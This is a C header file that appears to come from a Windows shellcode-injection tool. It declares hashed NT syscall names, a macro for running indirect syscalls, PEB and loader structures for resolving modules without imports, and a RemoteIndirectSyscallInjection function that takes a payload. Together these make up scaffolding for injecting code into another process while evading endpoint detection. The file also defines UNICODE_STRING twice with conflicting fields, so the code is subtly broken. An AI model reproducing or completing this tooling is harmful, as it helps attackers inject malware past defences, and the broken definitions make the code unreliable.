#pragma once
#include <Windows.h>
#include <stdio.h>
#include <stdint.h>
#include <TlHelp32.h>

#define          NtAllocateVirtualMemory_HASH    0xE0762FEB
#define          NtWriteVirtualMemory_HASH       0xE4879939
#define          NtCreateThreadEx_HASH           0x2073465A
#define          NtProtectVirtualMemory_HASH     0x5C2D1A97
#define          NtWaitForSingleObject_HASH      0xDD554681
#define          ntdll_dll_HASH                  0x84C05E40

#define CRC_HASH 0xEDB88320

#define SEARCH_RANGE 0x100
#define DOWN 32
#define UP -32

#define U_PTR( x )			( ULONG_PTR )( x )
#define C_PTR( x )			( PVOID )( x )

#define NtCurrentProcess() ((HANDLE)(LONG_PTR)-1)
#define STATUS_SUCCESS (NTSTATUS)0x00000000L
#define OKAY(MSG, ...) printf("[+] "		  MSG "\n", ##__VA_ARGS__)
#define INFO(MSG, ...) printf("[*] "          MSG "\n", ##__VA_ARGS__)
#define WARN(MSG, ...) fprintf(stderr, "[-] " MSG "\n", ##__VA_ARGS__)
#define CHAR(MSG, ...) printf("[>] Press <Enter> to "		MSG "\n", ##__VA_ARGS__)
#define PRINT_ERROR(MSG, ...) fprintf(stderr, "[!] " MSG " Failed! Error: 0x%lx""\n", GetLastError())
#define NT_ERROR(MSG, ...) fprintf(stderr, "[!] " MSG " Failed! Error: 0x%08X""\n", Status)

extern VOID InitializeSyscalls(DWORD SSN, PVOID SyscallGate);
extern NTSTATUS ExecuteIndirect(...);

#define RUN_SYSCALL(Status, FunctionHash, ...)                      \
    do {                                                            \
        Syscaller SysGate = { 0 };                                  \
        if (!ResolveIndirectSyscall((FunctionHash), &SysGate))      \
        {                                                           \
            PRINT_ERROR("ResolveIndirectSyscall");                  \
            break;                                                  \
        }                                                           \
        InitializeSyscalls(SysGate.SSN, SysGate.SyscallGate);      \
        (Status) = ((NTSTATUS(*)(...))ExecuteIndirect)(__VA_ARGS__);\
    } while(0)

typedef struct _UNICODE_STRING
{
    USHORT Length;
    USHORT MaximumLength;
    _Field_size_bytes_part_opt_(MaximumLength, Length) PWCH Buffer;
} UNICODE_STRING, * PUNICODE_STRING;

typedef struct _OBJECT_ATTRIBUTES
{
    ULONG Length;
    HANDLE RootDirectory;
    PUNICODE_STRING ObjectName;
    ULONG Attributes;
    PVOID SecurityDescriptor; // PSECURITY_DESCRIPTOR;
    PVOID SecurityQualityOfService; // PSECURITY_QUALITY_OF_SERVICE
} OBJECT_ATTRIBUTES, * POBJECT_ATTRIBUTES;

typedef struct _UNICODE_STRING {
    USHORT Length;                             // +0x00
    USHORT MaximumLength;                      // +0x02
    PWSTR  Buffer;                             // +0x08
} UNICODE_STRING, * PUNICODE_STRING;

typedef struct _RTL_USER_PROCESS_PARAMETERS {
    BYTE           Reserved1[16];
    PVOID          Reserved2[10];
    UNICODE_STRING ImagePathName;
    UNICODE_STRING CommandLine;
} RTL_USER_PROCESS_PARAMETERS, * PRTL_USER_PROCESS_PARAMETERS;

typedef struct _PEB_LDR_DATA
{
    ULONG Length;                                // +0x00
    UCHAR Initialized;                           // +0x04
    PVOID SsHandle;                              // +0x08
    LIST_ENTRY InLoadOrderModuleList;            // +0x10
    LIST_ENTRY InMemoryOrderModuleList;          // +0x20
    LIST_ENTRY InInitializationOrderModuleList;  // +0x30
} PEB_LDR_DATA, * PPEB_LDR_DATA;

typedef struct _LDR_DATA_TABLE_ENTRY
{
    LIST_ENTRY InLoadOrderLinks;               // +0x00
    LIST_ENTRY InMemoryOrderLinks;             // +0x10
    LIST_ENTRY InInitializationOrderLinks;     // +0x20
    PVOID DllBase;                             // +0x30
    PVOID EntryPoint;                          // +0x38
    ULONG SizeOfImage;                         // +0x40
    UNICODE_STRING FullDllName;                // +0x48
    UNICODE_STRING BaseDllName;                // +0x58
    ULONG Flags;                               // +0x68
    USHORT LoadCount;                          // +0x6C
    USHORT TlsIndex;                           // +0x6E
    LIST_ENTRY HashLinks;                      // +0x70
    ULONG TimeDateStamp;                       // +0x80
} LDR_DATA_TABLE_ENTRY, * PLDR_DATA_TABLE_ENTRY;

typedef struct _PEB {
    BYTE                          Reserved1[2];
    BYTE                          BeingDebugged;
    BYTE                          Reserved2[1];
    PVOID                         Reserved3[2];
    PPEB_LDR_DATA                 Ldr;
    PRTL_USER_PROCESS_PARAMETERS  ProcessParameters;
    PVOID                         Reserved4[3];
    PVOID                         AtlThunkSListPtr;
    PVOID                         Reserved5;
    ULONG                         Reserved6;
    PVOID                         Reserved7;
    ULONG                         Reserved8;
    ULONG                         AtlThunkSListPtr32;
    PVOID                         Reserved9[45];
    BYTE                          Reserved10[96];
    BYTE                          Reserved11[128];
    PVOID                         Reserved12[1];
    ULONG                         SessionId;
} PEB, * PPEB;

typedef struct
{

    PVOID		NtExportAddress;	// Nt Function Address
    PVOID		SyscallGate;		// Syscall instruction
    uint16_t	SSN;

} Syscaller;

BOOLEAN
ResolveIndirectSyscall
(
    _In_	uint64_t	FunctionHash,
    _Out_	Syscaller* SyscallGate
);

BOOLEAN
RemoteIndirectSyscallInjection
(
    _In_ PVOID Payload,
    _In_ SIZE_T PayloadSize
);